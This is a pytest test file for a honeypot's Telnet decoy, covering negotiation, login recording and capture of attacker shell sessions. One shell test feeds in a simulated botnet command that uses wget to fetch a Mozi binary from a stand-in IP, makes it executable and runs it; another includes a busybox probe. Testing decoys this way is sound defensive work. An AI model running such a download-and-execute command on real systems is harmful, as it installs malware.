"""The Telnet decoy: negotiation, login policy, and the shared shell."""

import asyncio

import pytest

from honeypot.core.config import config
from honeypot.core.identity import reset_identity
from honeypot.core.session import session_manager
from honeypot.emulators import ssh as ssh_module
from honeypot.emulators import telnet as telnet_module
from honeypot.emulators.telnet import (
    DO, DONT, IAC, OPT_ECHO, SB, SE, WILL, WONT,
    TelnetHoneypot, TelnetLineReader,
)

PORT = 24323


@pytest.fixture(autouse=True)
def _env(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "bind_address", "127.0.0.1")
    monkeypatch.setattr(config, "enable_anti_fingerprinting", False)
    monkeypatch.setattr(config, "session_capture_dir", str(tmp_path / "sessions"))
    monkeypatch.setattr(config, "file_capture_dir", str(tmp_path / "uploads"))
    ssh_module._failures_by_ip.clear()
    reset_identity()
    yield
    reset_identity()


@pytest.fixture
def ingested(monkeypatch):
    captured = []

    async def capture(session):
        captured.append(session.to_backend_payload(1))

    monkeypatch.setattr(session_manager, "_send_to_backend", capture)
    return captured


@pytest.fixture
async def telnet():
    honeypot = TelnetHoneypot(port=PORT)
    await honeypot.start()
    yield honeypot
    await honeypot.stop()


async def _read_until(reader, token: bytes, timeout=5) -> bytes:
    data = b""
    try:
        while token not in data:
            chunk = await asyncio.wait_for(reader.read(4096), timeout=timeout)
            if not chunk:
                break
            data += chunk
    except asyncio.TimeoutError:
        pass
    return data


async def _connect():
    """Open a connection and get to the login prompt.

    telnetd sends nothing after its first four requests until they are
    answered, so the client has to take part: this one refuses every option,
    which is what a bot's hand-written telnet does. Returns the reader, the
    writer and everything received up to the prompt.
    """
    reader, writer = await asyncio.open_connection("127.0.0.1", PORT)
    data, position = b"", 0
    while not data.endswith(b"login: "):
        chunk = await asyncio.wait_for(reader.read(4096), timeout=5)
        if not chunk:
            break
        data += chunk
        while True:
            start = data.find(bytes([IAC]), position)
            if start < 0 or start + 3 > len(data):
                break
            verb, option = data[start + 1], data[start + 2]
            if verb == DO:
                writer.write(bytes([IAC, WONT, option]))
            elif verb == WILL:
                writer.write(bytes([IAC, DONT, option]))
            position = start + 3
    return reader, writer, data


async def _login(reader, writer, user=b"root", password=b"root"):
    writer.write(user + b"\r\n")
    await _read_until(reader, b"Password: ")
    writer.write(password + b"\r\n")
    await writer.drain()
    return await _read_until(reader, b"$ ") if user != b"root" else await _read_until(reader, b"# ")


class TestLineReader:
    def test_strips_negotiation_and_answers_it(self):
        parser = TelnetLineReader()
        text = parser.feed(bytes([IAC, DO, OPT_ECHO, IAC, WILL, 24, IAC, DO, 31]) + b"root\r\n")
        assert text == b"root\n"
        # WILL for an option we do not want → DONT; DO for one we do not provide → WONT.
        assert bytes([IAC, DONT, 24]) in parser.replies
        assert bytes([IAC, WONT, 31]) in parser.replies
        # DO ECHO needs no reply: the server already WILLed it.
        assert bytes([IAC, WILL, OPT_ECHO]) not in parser.replies

    def test_subnegotiation_is_swallowed_even_across_segments(self):
        parser = TelnetLineReader()
        first = parser.feed(bytes([IAC, SB, 31, 0, 80, 0]))
        second = parser.feed(bytes([24, IAC, SE]) + b"ls\r\x00")
        assert first == b"" and second == b"ls\n"
        assert ("SB", 31) in parser.negotiations

    def test_the_terminal_and_its_size_are_kept(self):
        parser = TelnetLineReader()
        assert parser.terminal == "network" and parser.size == (80, 24)
        parser.feed(bytes([IAC, SB, 24, 0]) + b"XTERM-256color;rm\n" + bytes([IAC, SE, IAC, SB, 31, 0, 120, 0, 40, IAC, SE]))
        assert parser.terminal == "xterm-256colorrm" and parser.size == (120, 40)
        parser.feed(bytes([IAC, SB, 24, 0, IAC, SE, IAC, SB, 31, IAC, SE, IAC, SB, IAC, SE]))
        assert parser.terminal == "xterm-256colorrm" and parser.size == (120, 40)

    def test_escaped_iac_is_data(self):
        parser = TelnetLineReader()
        assert parser.feed(bytes([IAC, IAC]) + b"x\r\n") == b"\xffx\n"

    def test_cr_lf_and_cr_nul_both_end_a_line(self):
        parser = TelnetLineReader()
        assert parser.feed(b"a\r\nb\r\x00c\rd") == b"a\nb\nc\nd"

    def test_backspace_edits_the_line(self):
        assert TelnetHoneypot._apply_backspaces(b"lsx\x08 -la\x7f\x7f") == b"ls -"


class TestLogin:
    async def test_failed_then_successful_attempts_are_recorded(self, telnet, ingested):
        reader, writer, banner = await _connect()
        assert b"Ubuntu" in banner and bytes([IAC, WILL, OPT_ECHO]) in banner
        writer.write(b"root\r\n")
        await _read_until(reader, b"Password: ")
        writer.write(b"wrong-guess\r\n")
        refused = await _read_until(reader, b"login: ")
        assert b"Login incorrect" in refused
        writer.write(b"root\r\n")
        await _read_until(reader, b"Password: ")
        writer.write(b"root\r\n")
        prompt = await _read_until(reader, b"# ")
        assert b"Last login" in prompt and b"root@" in prompt
        writer.write(b"exit\r\n")
        await writer.drain()
        await _read_until(reader, b"logout")
        writer.close()
        await asyncio.sleep(0.2)
        assert len(ingested) == 1
        payload = ingested[0]
        assert payload["protocol"] == "telnet"
        creds = payload["credentials"]
        assert [c["success"] for c in creds] == [False, True]
        assert creds[0]["password"] == "wrong-guess"
        assert payload["failed_logins"] == 1

    async def test_a_client_that_agrees_is_asked_for_its_terminal(self, telnet, ingested):
        reader, writer = await asyncio.open_connection("127.0.0.1", PORT)
        writer.write(bytes([IAC, WILL, 24, IAC, WONT, 32, IAC, WONT, 35, IAC, WONT, 39]))
        await _read_until(reader, bytes([IAC, SB, 24, 1, IAC, SE]))
        writer.write(bytes([IAC, SB, 24, 0]) + b"XTERM" + bytes([IAC, SE, IAC, WILL, 31, IAC, SB, 31, 0, 132, 0, 50, IAC, SE]))
        await _read_until(reader, b"login: ")
        await _login(reader, writer)
        writer.write(b"echo $TERM; stty size; env | grep -c SSH_\r\n")
        shown = await _read_until(reader, b"0\r\n\x1b]0;")
        assert b"\r\nxterm\r\n50 132\r\n0\r\n" in shown
        writer.close()

    async def test_a_client_that_agrees_and_then_says_nothing_is_let_in(self, telnet, ingested, monkeypatch):
        monkeypatch.setattr(telnet_module, "DETAILS_TIMEOUT", 0.1)
        reader, writer = await asyncio.open_connection("127.0.0.1", PORT)
        writer.write(b"".join(bytes([IAC, WILL, option]) for option in (24, 32, 35, 39)))
        shown = await _read_until(reader, bytes([IAC, DO, 31]))
        assert b"".join(bytes([IAC, SB, option, 1, IAC, SE]) for option in (32, 35, 39, 24)) in shown
        writer.write(bytes([IAC, WONT, 31]))
        assert b"login: " in await _read_until(reader, b"login: ")
        writer.close()

    async def test_soft_accept_after_repeated_failures(self, telnet, ingested):
        reader, writer, _ = await _connect()
        for _ in range(3):
            writer.write(b"admin\r\n")
            await _read_until(reader, b"Password: ")
            writer.write(b"nope\r\n")
            await _read_until(reader, b"login: ")
        writer.write(b"admin\r\n")
        await _read_until(reader, b"Password: ")
        writer.write(b"still-nope\r\n")
        prompt = await _read_until(reader, b"$ ")
        assert b"admin@" in prompt
        writer.close()
        await asyncio.sleep(0.2)
        assert [c["success"] for c in ingested[0]["credentials"]] == [False, False, False, True]

    async def test_eof_at_the_password_prompt_ends_the_session(self, telnet, ingested):
        reader, writer, _ = await _connect()
        writer.write(b"root\r\n")
        await _read_until(reader, b"Password: ")
        writer.close()
        await asyncio.sleep(0.3)
        assert len(ingested) == 1
        assert ingested[0]["credentials"] == []
        # Ended, not leaked: other suites may hold their own active sessions.
        active = {s.session_id for s in await session_manager.get_active_sessions()}
        assert ingested[0]["session_id"] not in active


class TestShell:
    async def test_busybox_probe_and_download_are_answered_and_recorded(self, telnet, ingested):
        reader, writer, _ = await _connect()
        await _login(reader, writer)
        writer.write(b"/bin/busybox ECCHI\r\n")
        out = await _read_until(reader, b"# ")
        assert b"ECCHI: applet not found" in out
        writer.write(b"cd /tmp; wget http://198.51.100.9/bins/Mozi.m -O Mozi.m; chmod 777 Mozi.m; ./Mozi.m\r\n")
        out = await _read_until(reader, b"# ")
        assert b"Mozi.m" in out
        writer.write(b"uname -a\r\n")
        out = await _read_until(reader, b"# ")
        assert b"Linux" in out
        writer.write(b"exit\r\n")
        await writer.drain()
        await _read_until(reader, b"logout")
        writer.close()
        await asyncio.sleep(0.3)
        payload = ingested[0]
        commands = payload["commands"]
        assert commands[0] == "/bin/busybox ECCHI"
        assert any(c.startswith("cd /tmp; wget") for c in commands)
        downloads = [e for e in payload["events"] if e.get("event_type") == "file_download"]
        assert downloads and downloads[0]["url"] == "http://198.51.100.9/bins/Mozi.m"
        transcript = payload["transcript"]
        assert transcript[0]["command"] == "/bin/busybox ECCHI"
        assert "applet not found" in transcript[0]["output"]
        assert {"command", "output", "exit_code", "timestamp"} <= set(transcript[0])
        assert payload["keystroke_count"] > 0

    async def test_shell_written_file_is_captured(self, telnet, ingested):
        reader, writer, _ = await _connect()
        await _login(reader, writer)
        writer.write(b"echo IyEvYmluL3NoCmVjaG8gaGkK | base64 -d > /tmp/x.sh\r\n")
        await _read_until(reader, b"# ")
        writer.write(b"exit\r\n")
        await writer.drain()
        writer.close()
        await asyncio.sleep(0.4)
        uploads = ingested[0]["uploads"]
        assert uploads and uploads[0]["filename"] == "x.sh"

    async def test_a_client_that_refused_echo_is_echoed_all_the_same(self, telnet, ingested):
        # This used to assert the opposite: no echo for a client that had
        # not agreed to character mode. The real telnetd does echo — its
        # reply to "root" from a client refusing every option was
        # "root\r\nPassword: " (telnet.login.after_username in the
        # fingerprint baseline) — so the decoy does too.
        reader, writer, _ = await _connect()
        writer.write(b"root\r\n")
        data = await _read_until(reader, b"Password: ")
        assert data == b"root\r\nPassword: "
        writer.close()
        await asyncio.sleep(0.2)
